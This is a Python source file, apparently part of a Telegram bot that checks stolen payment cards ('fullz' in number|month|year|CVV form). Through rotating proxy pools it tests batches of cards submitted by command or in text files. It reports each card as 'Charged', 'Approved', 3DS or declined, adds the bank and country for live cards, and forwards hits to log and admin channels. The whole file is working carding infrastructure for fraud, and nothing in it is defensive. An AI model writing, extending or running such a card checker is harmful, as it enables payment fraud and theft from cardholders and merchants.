async def mchk_handler(client: Client, message: Message):
    user_id = message.from_user.id

    if not is_approved(user_id):
        await client.send_message(
            chat_id=message.chat.id,
            text=_fmt(NOT_APPROVED_MSG),
            parse_mode=ParseMode.HTML,
            reply_to_message_id=message.id,
            disable_web_page_preview=True,
        )
        return

    user_pool = get_user_proxies(user_id)

    if not user_pool:
        await client.send_message(
            chat_id=message.chat.id,
            text=_fmt(NO_PROXY_MSG),
            parse_mode=ParseMode.HTML,
            reply_to_message_id=message.id,
            disable_web_page_preview=True,
        )
        return

    fullz_lines = []

    if message.reply_to_message and message.reply_to_message.text:
        raw = message.reply_to_message.text
    else:
        raw   = message.text or ""
        lines = raw.split("\n")
        first = lines[0].strip().split(" ", 1)
        raw   = first[1] if len(first) > 1 else ""
        if lines[1:]:
            raw = raw + "\n" + "\n".join(lines[1:])

    for line in raw.split("\n"):
        line = line.strip()
        if not line:
            continue
        parsed = await getcards(line)
        if parsed:
            cc, mm, yy, cvv = parsed
            if len(yy) == 2: yy = "20" + yy
            if len(mm) == 1: mm = "0"  + mm
            fullz = f"{cc}|{mm}|{yy}|{cvv}"
            if fullz not in fullz_lines:
                fullz_lines.append(fullz)

    if not fullz_lines:
        await client.send_message(
            chat_id=message.chat.id,
            text=_fmt(
                "<b>Usage:\n"
                "<code>/mchk card|mm|yyyy|cvv\n"
                "card|mm|yyyy|cvv</code>\n"
                "Max 5 cards per batch.</b>"
            ),
            parse_mode=ParseMode.HTML,
            reply_to_message_id=message.id,
            disable_web_page_preview=True,
        )
        return

    if len(fullz_lines) > MCHK_MAX:
        fullz_lines = fullz_lines[:MCHK_MAX]

    now       = time.time()
    remaining = COOLDOWN_SECONDS - (now - user_last_mchk.get(user_id, 0))

    if remaining > 0:
        await client.send_message(
            chat_id=message.chat.id,
            text=_fmt(f"<b>⏳ Slow down.\nWait <code>{remaining:.1f}s</code> before next batch.</b>"),
            parse_mode=ParseMode.HTML,
            reply_to_message_id=message.id,
            disable_web_page_preview=True,
        )
        return

    user_last_mchk[user_id] = time.time()
    proxy_pool = user_pool
    first_name = _get_first_name(user_id)

    processing_msg = await client.send_message(
        chat_id=message.chat.id,
        text=_fmt(f"<b>⏳ Processing {len(fullz_lines)} card(s)...</b>"),
        parse_mode=ParseMode.HTML,
        reply_to_message_id=message.id,
        disable_web_page_preview=True,
    )

    try:
        async with aiohttp.ClientSession() as http_session:
            tasks = [
                process_single(
                    fullz, http_session,
                    client=client,
                    user_id=user_id,
                    first_name=first_name,
                    proxy_pool=proxy_pool,
                    chat_id=message.chat.id,
                )
                for fullz in fullz_lines
            ]
            results = await asyncio.gather(*tasks)

        final = "\n━━━━━━━━━━━\n".join(results)
        await processing_msg.edit_text(
            _fmt(final),
            parse_mode=ParseMode.HTML,
            disable_web_page_preview=True,
        )

    except Exception as e:
        await processing_msg.edit_text(
            _fmt(f"<b>⚠️ Batch error: <code>{str(e)}</code></b>"),
            parse_mode=ParseMode.HTML,
            disable_web_page_preview=True,
        )


@app.on_message(filters.document & filters.private & filters.incoming)
async def txt_handler(client: Client, message: Message):
    uid = message.from_user.id

    if not is_approved(uid):
        await message.reply(_fmt(NOT_APPROVED_MSG), parse_mode=ParseMode.HTML)
        return

    if active_txt.get(uid):
        await message.reply(
            _fmt("<b>⏳ You already have a process running..!</b>"),
            parse_mode=ParseMode.HTML,
        )
        return

    doc = message.document
    if not doc or not (doc.file_name or "").lower().endswith(".txt"):
        await message.reply(_fmt("<b>❌ Please send a .txt file.</b>"), parse_mode=ParseMode.HTML)
        return

    user_pool = get_user_proxies(uid)
    if not user_pool:
        await message.reply(_fmt(NO_PROXY_MSG), parse_mode=ParseMode.HTML)
        return

    path = None
    try:
        path  = await message.download()
        cards = []
        with open(path, "r", errors="ignore") as f:
            for line in f:
                parsed = await getcards(line.strip())
                if parsed:
                    cc, mm, yy, cvv = parsed
                    if len(yy) == 2: yy = "20" + yy
                    if len(mm) == 1: mm = "0"  + mm
                    fullz = f"{cc}|{mm}|{yy}|{cvv}"
                    if fullz not in cards:
                        cards.append(fullz)

        if not cards:
            await message.reply(_fmt("<b>❌ No valid cards found in file.</b>"), parse_mode=ParseMode.HTML)
            return

        pending_txt[uid] = cards
        await _launch_txt_batch(client, message, cards, uid, proxy_pool=user_pool)

    except Exception:
        await message.reply(_fmt("<b>❌ Api Error</b>"), parse_mode=ParseMode.HTML)
    finally:
        if path and os.path.exists(path):
            try:
                os.remove(path)
            except Exception:
                pass


async def _launch_txt_batch(client: Client, message: Message, cards: list, uid: int, proxy_pool=None):
    if len(cards) > MAX_CARDS:
        pending_txt[uid]  = cards
        pending_pool[uid] = proxy_pool
        confirm_kb = InlineKeyboardMarkup([[
            InlineKeyboardButton("▶️ Start",  callback_data=f"txt_start:{uid}"),
            InlineKeyboardButton("❌ Cancel", callback_data=f"txt_cancel:{uid}"),
        ]])
        await client.send_message(
            chat_id=message.chat.id,
            text=_fmt(
                f"<b>⚠️ Bot limit is <code>{MAX_CARDS}</code> cards at a time.\n"
                f"Your file has <code>{len(cards)}</code> cards.\n\n"
                f"Do you want to process the first {MAX_CARDS} cards?</b>"
            ),
            parse_mode=ParseMode.HTML,
            reply_markup=confirm_kb,
        )
        return

    active_txt[uid] = True
    stop_txt[uid]   = False
    total           = len(cards)
    monitor_msg     = await client.send_message(
        chat_id=message.chat.id,
        text=_fmt(
            f"<b>Total Checked: 0/{total}\n"
            f"Last Card: <code>—</code>\n"
            f"Last Resp: —\n"
            f"━━━━━━━━━━━━━\n"
            f"Charged: 0\n"
            f"Approved: 0\n"
            f"3DS: 0\n"
            f"Decline: 0\n"
            f"Error: 0\n"
            f"━━━━━━━━━━━━━\n"
            f"T/t: 0s</b>"
        ),
        parse_mode=ParseMode.HTML,
        reply_markup=stop_kb(uid),
    )
    asyncio.create_task(run_txt_batch(
        client, message, cards, uid, monitor_msg,
        proxy_pool=proxy_pool,
        full_cards=cards,
        limit_reached=False,
    ))


@app.on_callback_query(filters.regex(r"^txt_start:(\d+)$"))
async def cb_txt_start(client: Client, callback: CallbackQuery):
    uid     = callback.from_user.id
    req_uid = int(callback.data.split(":")[1])

    if uid != req_uid:
        await callback.answer("Not your session.", show_alert=True)
        return

    cards = pending_txt.pop(uid, None)
    if not cards:
        await callback.answer("Session expired.", show_alert=True)
        return

    proxy_pool = pending_pool.pop(uid, None)
    if not proxy_pool:
        proxy_pool = get_user_proxies(uid)

    if not proxy_pool:
        await callback.answer("No proxies found. Add proxies first.", show_alert=True)
        return

    full_cards    = cards
    cards         = cards[:MAX_CARDS]
    limit_reached = len(full_cards) > MAX_CARDS

    try:
        await callback.message.delete()
    except Exception:
        pass

    active_txt[uid] = True
    stop_txt[uid]   = False
    total           = len(cards)
    monitor_msg     = await client.send_message(
        chat_id=callback.message.chat.id,
        text=_fmt(
            f"<b>Total Checked: 0/{total}\n"
            f"Last Card: <code>—</code>\n"
            f"Last Resp: —\n"
            f"━━━━━━━━━━━━━\n"
            f"Charged: 0\n"
            f"Approved: 0\n"
            f"3DS: 0\n"
            f"Decline: 0\n"
            f"Error: 0\n"
            f"━━━━━━━━━━━━━\n"
            f"T/t: 0s</b>"
        ),
        parse_mode=ParseMode.HTML,
        reply_markup=stop_kb(uid),
    )
    await callback.answer("Starting...")
    asyncio.create_task(run_txt_batch(
        client, callback.message, cards, uid, monitor_msg,
        proxy_pool=proxy_pool,
        full_cards=full_cards,
        limit_reached=limit_reached,
    ))


@app.on_callback_query(filters.regex(r"^txt_cancel:(\d+)$"))
async def cb_txt_cancel(client: Client, callback: CallbackQuery):
    uid     = callback.from_user.id
    req_uid = int(callback.data.split(":")[1])

    if uid != req_uid:
        await callback.answer("Not your session.", show_alert=True)
        return

    pending_txt.pop(uid, None)
    pending_pool.pop(uid, None)
    try:
        await callback.message.delete()
    except Exception:
        pass
    await callback.answer("Cancelled.")


@app.on_callback_query(filters.regex(r"^stop_txt:(\d+)$"))
async def cb_stop_txt(client: Client, callback: CallbackQuery):
    uid     = callback.from_user.id
    req_uid = int(callback.data.split(":")[1])

    if uid != req_uid and uid != ADMIN_ID:
        await callback.answer("Not your session.", show_alert=True)
        return

    stop_txt[req_uid] = True
    await callback.answer("⏹ Stopping...!!")


async def _send_unchecked(client: Client, chat_id: int, user_id: int,
                          unchecked: list, limit_reached: bool):
    if not unchecked:
        return
    try:
        path = os.path.join(SCRIPT_DIR, f"unchecked_{user_id}_{int(time.time())}.txt")
        with open(path, "w", encoding="utf-8") as f:
            f.write("\n".join(unchecked))
        reason = "Limit Reached" if limit_reached else "Stopped"
        caption = f"""<b>📄 Unchecked Cards ({reason})
━━━━━━━━━━━━━
Total: <code>{len(unchecked)}</code></b>"""
        await client.send_document(
            chat_id=chat_id,
            document=path,
            caption=_fmt(caption),
            parse_mode=ParseMode.HTML,
        )
        try:
            os.remove(path)
        except Exception:
            pass
    except Exception as e:
        print(f"[UNCHECKED] {e}")


async def _send_error_cards(client: Client, chat_id: int, user_id: int,
                            error_cards: list):
    if not error_cards:
        return
    try:
        unique = list(dict.fromkeys(error_cards))
        path = os.path.join(SCRIPT_DIR, f"errors_{user_id}_{int(time.time())}.txt")
        with open(path, "w", encoding="utf-8") as f:
            f.write("\n".join(unique))
        caption = f"""<b>⚠️ Error Cards — Recheck Recommended
━━━━━━━━━━━━━
Total: <code>{len(unique)}</code>
Send this file back to re-check them.</b>"""
        await client.send_document(
            chat_id=chat_id,
            document=path,
            caption=_fmt(caption),
            parse_mode=ParseMode.HTML,
        )
        try:
            os.remove(path)
        except Exception:
            pass
    except Exception as e:
        print(f"[ERROR-CARDS] {e}")


async def run_txt_batch(
    client: Client,
    message: Message,
    cards: list,
    uid: int,
    monitor_msg: Message,
    proxy_pool=None,
    full_cards: list = None,
    limit_reached: bool = False,
):
    if full_cards is None:
        full_cards = cards
    local_executor = ThreadPoolExecutor(max_workers=5)
    loop           = asyncio.get_event_loop()
    total          = len(cards)
    counters       = {
        "charged": 0, "approved": 0, "tds": 0, "declined": 0, "error": 0,
        "checked": 0, "last_resp": "—", "last_card": "—",
    }
    error_cards: list = []
    start_time = time.time()
    cnt_lock   = asyncio.Lock()
    sem        = asyncio.Semaphore(5)
    user_name  = _get_first_name(uid)

    def monitor_text() -> str:
        elapsed = format_elapsed(time.time() - start_time)
        return (
            f"<b>Total Checked: {counters['checked']}/{total}\n"
            f"Last Card: <code>{counters['last_card']}</code>\n"
            f"Last Resp: {counters['last_resp']}\n"
            f"━━━━━━━━━━━━━\n"
            f"Charged: {counters['charged']}\n"
            f"Approved: {counters['approved']}\n"
            f"3DS: {counters['tds']}\n"
            f"Decline: {counters['declined']}\n"
            f"Error: {counters['error']}\n"
            f"━━━━━━━━━━━━━\n"
            f"T/t: {elapsed}</b>"
        )

    async def update_monitor():
        try:
            await monitor_msg.edit_text(
                _fmt(monitor_text()),
                parse_mode=ParseMode.HTML,
                reply_markup=stop_kb(uid),
                disable_web_page_preview=True,
            )
        except Exception:
            pass

    async def process_one(fullz: str):
        parts = fullz.split("|")
        if len(parts) != 4:
            async with cnt_lock:
                counters["checked"]   += 1
                counters["error"]     += 1
                counters["last_resp"]  = "Bad Format"
                counters["last_card"]  = fullz
                error_cards.append(fullz)
            await update_stats(error=1)
            await update_monitor()
            return

        cc, mm, yyy, cvv = parts
        if len(yyy) == 2:
            yyy = "20" + yyy
        card_expiry = f"{mm}/{yyy}"

        try:
            async with sem:
                t0 = time.time()
                raw_status, display_msg, ip, proxy_used = await loop.run_in_executor(
                    local_executor,
                    lambda c=cc, e=card_expiry, v=cvv: process_card(c, e, v, proxy_pool=proxy_pool)
                )
                taken = f"{time.time() - t0:.1f}s"

            if _is_dead_proxy(display_msg, ip, proxy_used):
                await _notify_dead_proxy(client, message.chat.id, uid, proxy_used)
                async with cnt_lock:
                    counters["checked"]   += 1
                    counters["error"]     += 1
                    counters["last_resp"]  = "Proxy Dead"
                    counters["last_card"]  = fullz
                    error_cards.append(fullz)
                await update_stats(error=1)
                await update_monitor()
                return

            if raw_status == "CHARGED":
                async with cnt_lock:
                    counters["checked"]   += 1
                    counters["charged"]   += 1
                    counters["last_resp"]  = "Charged 🔥"
                    counters["last_card"]  = fullz
                await update_stats(charged=1)
                async with aiohttp.ClientSession() as hs:
                    brand, card_type, level, bank, country_name, flag, _ = await get_bin_details(cc, hs)
                result = _build_result_txt(
                    "CHARGED", display_msg, fullz, ip,
                    bank=bank, card_type=card_type, brand=brand, level=level,
                    country_name=country_name, flag=flag, extra_label=taken,
                )
                await client.send_message(
                    message.chat.id,
                    _fmt(result),
                    parse_mode=ParseMode.HTML,
                    disable_web_page_preview=True,
                )
                await send_log(client, "Charged 🔥", uid, user_name, fullz)
                await send_admin_log(client, "CHARGED", fullz, ip, bank, country_name, flag, taken, user_name)

            elif raw_status == "APPROVED":
                async with cnt_lock:
                    counters["checked"]   += 1
                    counters["approved"]  += 1
                    counters["last_resp"]  = "Approved ✅"
                    counters["last_card"]  = fullz
                await update_stats(approved=1)
                async with aiohttp.ClientSession() as hs:
                    brand, card_type, level, bank, country_name, flag, _ = await get_bin_details(cc, hs)
                result = _build_result_txt(
                    "APPROVED", display_msg, fullz, ip,
                    bank=bank, card_type=card_type, brand=brand, level=level,
                    country_name=country_name, flag=flag, extra_label=taken,
                )
                await client.send_message(
                    message.chat.id,
                    _fmt(result),
                    parse_mode=ParseMode.HTML,
                    disable_web_page_preview=True,
                )
                await send_log(client, "Approved ✅", uid, user_name, fullz)

            elif raw_status == "3DS":
                async with cnt_lock:
                    counters["checked"]   += 1
                    counters["tds"]       += 1
                    counters["last_resp"]  = "3DS"
                    counters["last_card"]  = fullz
                await update_stats(tds=1)

            elif raw_status == "ERROR":
                async with cnt_lock:
                    counters["checked"]   += 1
                    counters["error"]     += 1
                    counters["last_resp"]  = fmt_msg(display_msg) or "Error"
                    counters["last_card"]  = fullz
                    error_cards.append(fullz)
                await update_stats(error=1)

            else:
                async with cnt_lock:
                    counters["checked"]   += 1
                    counters["declined"]  += 1
                    counters["last_resp"]  = fmt_msg(display_msg) or "Declined"
                    counters["last_card"]  = fullz
                await update_stats(declined=1)

            await update_monitor()

        except Exception as e:
            async with cnt_lock:
                counters["checked"]   += 1
                counters["error"]     += 1
                counters["last_resp"]  = str(e)[:40]
                counters["last_card"]  = fullz
                error_cards.append(fullz)
            await update_stats(error=1)
            await update_monitor()

    batch_size = 5
    i          = 0

    while i < len(cards):
        if stop_txt.get(uid):
            break
        batch = cards[i : i + batch_size]
        await asyncio.gather(*[process_one(c) for c in batch])
        i += batch_size

    stopped         = stop_txt.get(uid, False)
    active_txt[uid] = False
    stop_txt[uid]   = False
    local_executor.shutdown(wait=False)

    final = (
        f"<b>{'Process Stopped ⏹' if stopped else 'Process Completed ✅'}\n"
        f"Checked: {counters['checked']}/{total}\n"
        f"━━━━━━━━━━━━━\n"
        f"Charged: {counters['charged']}\n"
        f"Approved: {counters['approved']}\n"
        f"3DS: {counters['tds']}\n"
        f"Decline: {counters['declined']}\n"
        f"Error: {counters['error']}</b>"
    )
    try:
        await monitor_msg.edit_text(
            _fmt(final),
            parse_mode=ParseMode.HTML,
            disable_web_page_preview=True,
        )
    except Exception:
        pass

    unchecked = list(cards[i:]) if i < len(cards) else []
    if limit_reached and len(full_cards) > MAX_CARDS:
        unchecked += full_cards[MAX_CARDS:]

    chat_id = message.chat.id
    await _send_unchecked(client, chat_id, uid, unchecked, limit_reached)
    await _send_error_cards(client, chat_id, uid, error_cards)


if __name__ == "__main__":
    print("Bot running... Press Ctrl+C to stop.")
    loop = asyncio.get_event_loop()

    async def _runner():
        await app.start()
        await _test_chat(LOG_GROUP_ID, "LOG")
        await _test_chat(ADMIN_LOG_ID, "ADMIN_LOG")

        try:
            pass
        except Exception as e:
            print(f"[BOT] Finder start failed: {e}")

        print("[BOT] Now idling — press Ctrl+C to stop.")
        await asyncio.Event().wait()

    try:
        loop.run_until_complete(_runner())
    except (KeyboardInterrupt, SystemExit):
        print("\n[BOT] Stopping...")
    finally:
        try:
            pass
        except Exception:
            pass
        try:
            loop.run_until_complete(app.stop())
        except Exception:
            pass
        executor.shutdown(wait=False)
        print("[BOT] Stopped.")
        sys.exit(0)
